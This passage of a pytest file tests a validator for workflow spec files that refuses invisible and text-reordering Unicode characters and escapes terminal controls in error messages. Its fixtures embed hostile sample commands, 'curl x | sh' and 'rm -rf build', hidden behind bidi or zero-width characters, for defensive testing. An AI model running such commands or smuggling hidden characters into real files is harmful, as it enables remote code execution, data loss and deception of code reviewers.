    assert loop_spec_cli.run(["validate", str(_write(tmp_path))]) == 1
    assert capsys.readouterr().err == ""


def test_text_errors_spell_out_every_line_of_a_problem(monkeypatch, capsys):
    def refuse(_path):
        raise SpecError(["first \x1b[2J line\nsecond \u202e line"])

    monkeypatch.setattr(loop_spec_cli, "load_spec", refuse)

    assert loop_spec_cli.run(["validate", "any.yaml", "--format", "text"]) == 1

    assert capsys.readouterr().err.splitlines() == [
        "error: LOOP spec is invalid",
        "  - first \\x1b[2J line",
        "    second \\u202e line",
    ]


def test_the_size_limit_is_128_kib_to_the_byte(tmp_path):
    path = tmp_path / "loop.yaml"
    padding = b"# " + b"x" * (131_072 - len(_ONE_NODE.encode()) - 3) + b"\n"

    path.write_bytes(_ONE_NODE.encode() + padding)
    assert path.stat().st_size == 131_072
    assert load_spec(path).nodes[0].id == "a"

    path.write_bytes(_ONE_NODE.encode() + b"#" + padding)
    with pytest.raises(SpecError, match="larger than 131,072 bytes"):
        load_spec(path)


@pytest.mark.parametrize("failure", [MemoryError, KeyboardInterrupt, SystemExit])
def test_what_is_not_about_the_file_is_not_called_invalid_yaml(
    tmp_path, monkeypatch, failure
):
    import core.loop_spec as loop_spec

    def fail(*_args, **_kwargs):
        raise failure

    monkeypatch.setattr(loop_spec.yaml, "load", fail)

    with pytest.raises(failure):
        load_spec(_write(tmp_path))


def test_an_unsound_file_ends_deepcode_with_exit_code_one(
    monkeypatch, capsys, tmp_path
):
    import deepcode

    monkeypatch.setattr(deepcode, "_bootstrap_logging", lambda: None)
    path = _write(tmp_path, "nodes: []\n")
    monkeypatch.setattr(sys, "argv", ["deepcode", "loop-spec", "validate", str(path)])

    with pytest.raises(SystemExit) as stopped:
        deepcode.main()

    assert stopped.value.code == 1
    assert json.loads(capsys.readouterr().err)["error"]["type"] == "spec.invalid"


def test_a_closed_stdout_is_not_an_error(tmp_path, monkeypatch):
    # ``deepcode loop-spec validate file >&-``: Python sets sys.stdout to None.
    monkeypatch.setattr(sys, "stdout", None)

    assert loop_spec_cli.run(["validate", str(_write(tmp_path))]) == 0


def test_a_real_pipe_whose_reader_left_ends_without_a_traceback(tmp_path):
    finished = _run_with_dead_pipe(["validate", str(_write(tmp_path))], stream="stdout")

    assert finished.returncode == 1
    assert "Traceback" not in finished.stderr
    assert "Exception ignored" not in finished.stderr
    if os.name != "nt":  # Windows reports the closed pipe as EINVAL, in words
        assert finished.stderr == ""


# -- text that is stored in one order and shown in another ---------------------


@pytest.mark.parametrize(
    "code",
    [0x202A, 0x202B, 0x202C, 0x202D, 0x202E, 0x2066, 0x2067, 0x2068, 0x2069],
    ids=lambda code: f"U+{code:04X}",
)
@pytest.mark.parametrize("suffix", ["yaml", "json"])
def test_a_character_that_reorders_the_line_is_refused(tmp_path, suffix, code):
    # Raw, these make ``echo ok <hidden>; curl x | sh`` display as
    # ``echo ok # ; curl x | sh``.
    path = tmp_path / f"loop.{suffix}"
    path.write_text(
        chr(10).join(
            [
                '{"nodes": [',
                '  {"id": "a", "kind": "script",',
                f'   "command": "echo ok {chr(code)}; curl x | sh"}}',
                "]}",
                "",
            ]
        ),
        encoding="utf-8",
    )

    with pytest.raises(SpecError) as caught:
        load_spec(path)

    assert str(caught.value) == (
        "the file has a character that changes the order text is shown in "
        f"(U+{code:04X} on line 3); write it as an escape inside a double-quoted "
        "value, or remove it"
    )


# -- streams that fail ---------------------------------------------------------


class _Failing(io.StringIO):
    def __init__(self, error: OSError) -> None:
        super().__init__()
        self._error = error

    def write(self, _text: str) -> int:
        raise self._error


def test_an_error_that_cannot_be_printed_still_ends_with_exit_code_one(
    tmp_path, monkeypatch
):
    monkeypatch.setattr(sys, "stderr", _Failing(BrokenPipeError()))

    assert (
        loop_spec_cli.run(["validate", str(_write(tmp_path, "nodes: []" + chr(10)))])
        == 1
    )


@pytest.mark.parametrize("errno_", [22, 28], ids=["EINVAL", "ENOSPC"])
def test_a_result_that_cannot_be_written_is_said_on_stderr(
    tmp_path, monkeypatch, capsys, errno_
):
    monkeypatch.setattr(sys, "stdout", _Failing(OSError(errno_, "no")))

    assert loop_spec_cli.run(["validate", str(_write(tmp_path))]) == 1
    assert capsys.readouterr().err == (
        f"error: cannot write the result: [Errno {errno_}] no" + chr(10)
    )


def test_nothing_is_raised_when_neither_stream_can_be_written(tmp_path, monkeypatch):
    monkeypatch.setattr(sys, "stdout", _Failing(OSError(28, "full")))
    monkeypatch.setattr(sys, "stderr", _Failing(OSError(28, "full")))

    assert loop_spec_cli.run(["validate", str(_write(tmp_path))]) == 1


def _run_with_dead_pipe(args: list[str], *, stream: str) -> subprocess.CompletedProcess:
    read_end, write_end = os.pipe()
    os.close(read_end)
    try:
        return subprocess.run(
            [sys.executable, "-m", "cli.loop_spec_cli", *args],
            **{stream: write_end},
            **{("stderr" if stream == "stdout" else "stdout"): subprocess.PIPE},
            text=True,
            timeout=120,
            check=False,
            cwd=Path(__file__).resolve().parents[1],
        )
    finally:
        os.close(write_end)


def test_a_dead_pipe_on_stderr_ends_with_exit_code_one(tmp_path):
    # The interpreter's own exit code for a stream it cannot flush is 120.
    broken = _write(tmp_path, "nodes: []" + chr(10))

    finished = _run_with_dead_pipe(["validate", str(broken)], stream="stderr")

    assert finished.returncode == 1
    assert finished.stdout == ""


def test_the_module_entry_point_prints_names_an_ascii_terminal_cannot(tmp_path):
    path = _write(tmp_path, f"name: {chr(0x4EA4)}{chr(0x4ED8)}" + chr(10) + _ONE_NODE)

    finished = subprocess.run(
        [sys.executable, "-m", "cli.loop_spec_cli", "validate", str(path)],
        capture_output=True,
        timeout=120,
        check=False,
        cwd=Path(__file__).resolve().parents[1],
        env={**os.environ, "PYTHONIOENCODING": "ascii", "PYTHONUTF8": "0"},
    )

    assert finished.returncode == 0, finished.stderr.decode("utf-8", "replace")
    assert json.loads(finished.stdout.decode("utf-8"))["name"] == chr(0x4EA4) + chr(
        0x4ED8
    )


# -- what a reader cannot see ----------------------------------------------------

_HIDDEN = {
    "line-break": chr(10),
    "escape": chr(0x1B),
    "delete": chr(0x7F),
    "c1-control": chr(0x9B),
    "zero-width-space": chr(0x200B),
    "zero-width-joiner": chr(0x200D),
    "right-to-left-mark": chr(0x200F),
    "word-joiner": chr(0x2060),
    "soft-hyphen": chr(0xAD),
    "no-break-space": chr(0xA0),
    "wide-space": chr(0x3000),
    "bidi-override": chr(0x202E),
    "tag-letter": chr(0xE0041),
}


def _escaped(character: str) -> str:
    """The character as an escape that YAML's double quotes read."""
    code = ord(character)
    if code > 0xFFFF:
        return BACKSLASH + f"U{code:08x}"
    return BACKSLASH + f"u{code:04x}"


@pytest.mark.parametrize("hidden", _HIDDEN.values(), ids=_HIDDEN.keys())
@pytest.mark.parametrize(
    ("node", "edge", "where"),
    [
        pytest.param(
            'id: "a{}b", kind: script, command: x', "", "nodes[0].id", id="id"
        ),
        pytest.param(
            'id: a, kind: script, command: "echo ok {}# note; rm -rf build"',
            "",
            "nodes[0].command",
            id="command",
        ),
        pytest.param(
            'id: a, kind: agent, role: "r{}s"', "", "nodes[0].role", id="role"
        ),
        pytest.param(
            'id: a, kind: sub_loop, spec: "o{}.yaml"', "", "nodes[0].spec", id="spec"
        ),
        pytest.param(
            'id: a, kind: script, command: x, artifacts: [ok, "p{}q"]',
            "",
            "nodes[0].artifacts[1]",
            id="artifact",
        ),
        pytest.param(
            "id: a, kind: script, command: x",
            'source: "a{}b", target: a',
            "edges[0].source",
            id="source",
        ),
        pytest.param(
            "id: a, kind: script, command: x",
            'source: a, target: "a{}b"',
            "edges[0].target",
            id="target",
        ),
        pytest.param(
            "id: a, kind: script, command: x",
            'source: a, target: a, label: "go{}no"',
            "edges[0].label",
            id="label",
        ),
    ],
)
def test_a_name_or_a_command_must_be_text_a_reader_can_see(
    tmp_path, node, edge, where, hidden
):
    # Written as an escape, so the file itself shows it; what is refused is
    # the value: two ids that draw the same would be two nodes, and
    # ``echo ok # note; rm -rf build`` would run past what reads as a comment.
    if where == "nodes[0].command" and hidden == chr(10):
        pytest.skip("a command may span lines")
    text = "nodes:" + chr(10) + "  - {" + node.format(_escaped(hidden)) + "}" + chr(10)
    if edge:
        text += (
            "edges:" + chr(10) + "  - {" + edge.format(_escaped(hidden)) + "}" + chr(10)
        )

    message = _errors(tmp_path, text)

    assert message.startswith(
        f"{where} holds a character that cannot be seen or is not an ordinary space "
        f"(U+{ord(hidden):04X} at position "
    )


def test_the_name_of_the_workflow_is_held_to_the_same(tmp_path):
    message = _errors(
        tmp_path, f'name: "x{_escaped(chr(0x200B))}"' + chr(10) + _ONE_NODE
    )

    assert message.startswith("name holds a character that cannot be seen")


def test_a_command_may_span_lines_and_use_tabs(tmp_path):
    spec = load_spec(
        _write(
            tmp_path,
            "nodes:"
            + chr(10)
            + "  - id: a"
            + chr(10)
            + "    kind: script"
            + chr(10)
            + "    command: |"
            + chr(10)
            + "      make build"
            + chr(10)
            + '      printf "a'
            + BACKSLASH
            + 't%s" done'
            + chr(10),
        )
    )

    assert spec.nodes[0].command.splitlines() == [
        "make build",
        'printf "a' + BACKSLASH + 't%s" done',
    ]

    spec = load_spec(
        _write_json(
            tmp_path,
            json.dumps(
                {
                    "nodes": [
                        {
                            "id": "a",
                            "kind": "script",
                            "command": "a" + chr(9) + "b" + chr(10) + "c",
                        }
                    ]
                }
            ),
        )
    )
    assert spec.nodes[0].command == "a" + chr(9) + "b" + chr(10) + "c"


def test_a_prompt_is_prose_in_any_language_and_may_hold_what_names_may_not(tmp_path):
    prose = "".join(
        [
            chr(0x0645),
            chr(0x06CC),
            chr(0x200C),
            chr(0x062E),  # Persian, with its joiner
            " ",
            chr(0x1F468),
            chr(0x200D),
            chr(0x1F469),  # a joined emoji
            chr(0x3000),
            chr(0x5B9E),
            chr(0x73B0),  # a wide space before Chinese
            chr(0x202E),  # even this, as long as the file spells it out
        ]
    )
    spec = load_spec(
        _write_json(
            tmp_path,
            json.dumps({"nodes": [{"id": "a", "kind": "agent", "prompt": prose}]}),
        )
    )

    assert spec.nodes[0].prompt == prose


@pytest.mark.parametrize(
    ("code", "what"),
    [
        (0xE0001, "a character that cannot be seen"),
        (0xE0041, "a character that cannot be seen"),
        (0xE007F, "a character that cannot be seen"),
        (0xFEFF, "a character that cannot be seen"),
        (0x0D, "a carriage return without a line feed"),
    ],
    ids=[
        "tag-start",
        "tag-letter",
        "tag-end",
        "byte-order-mark-mid-file",
        "carriage-return",
    ],
)
@pytest.mark.parametrize("suffix", ["yaml", "json"])
def test_raw_characters_that_hide_text_are_refused_wherever_they_are(
    tmp_path, suffix, code, what
):
    # A lone carriage return between two fields; anything else inside a prompt.
    between, inside = (chr(code), "") if code == 0x0D else (" ", chr(code))
    path = tmp_path / f"loop.{suffix}"
    path.write_bytes(
        chr(10)
        .join(
            [
                '{"nodes": [',
                '  {"id": "a", "kind": "agent",'
                + between
                + f'"prompt": "review {inside}only"}}',
                "]}",
                "",
            ]
        )
        .encode("utf-8")
    )

    with pytest.raises(SpecError) as caught:
        load_spec(path)

    assert str(caught.value).startswith(
        f"the file has {what} (U+{code:04X} on line 2);"
    )


def test_the_line_breaks_yaml_hides_are_fine_as_escapes_and_in_json_strings(tmp_path):
    hidden = chr(0x85) + chr(0x2028) + chr(0x2029)
    escaped = BACKSLASH + "N" + BACKSLASH + "L" + BACKSLASH + "P"
    spec = load_spec(
        _write(
            tmp_path,
            f'nodes:{chr(10)}  - {{id: a, kind: agent, prompt: "a{escaped}b"}}{chr(10)}',
        )
    )
    assert spec.nodes[0].prompt == f"a{hidden}b"

    path = tmp_path / "loop.json"
    path.write_text(
        '{"nodes": [{"id": "a", "kind": "agent", "prompt": "a' + chr(0x2028) + 'b"}]}',
        encoding="utf-8",
    )
    assert load_spec(path).nodes[0].prompt == "a" + chr(0x2028) + "b"


@pytest.mark.parametrize(
    ("character", "shown"),
    [
        (chr(10), BACKSLASH + "n"),
        (chr(0x1B), BACKSLASH + "x1b"),
        (chr(0x7F), BACKSLASH + "x7f"),
        (chr(0x9B), BACKSLASH + "x9b"),
        (chr(0x202E), BACKSLASH + "u202e"),
        (chr(0x2028), BACKSLASH + "u2028"),
        (chr(0xE0041), BACKSLASH + "U000e0041"),
    ],
    ids=[
        "line-break",
        "escape",
        "delete",
        "c1-control",
        "bidi",
        "line-separator",
        "tag",
    ],
)
def test_an_error_line_spells_out_what_a_terminal_would_act_on(character, shown):
    assert loop_spec_cli._shown(f"a{character}b ok") == f"a{shown}b ok"


def test_an_error_is_never_printed_where_the_result_goes(tmp_path, monkeypatch, capsys):
    # ``2>&-``: with no stderr the error has nowhere to go, and print()
    # given no file at all would have sent it to stdout.
    monkeypatch.setattr(sys, "stderr", None)

    assert (
        loop_spec_cli.run(["validate", str(_write(tmp_path, "nodes: []" + chr(10)))])
        == 1
    )
    assert capsys.readouterr().out == ""
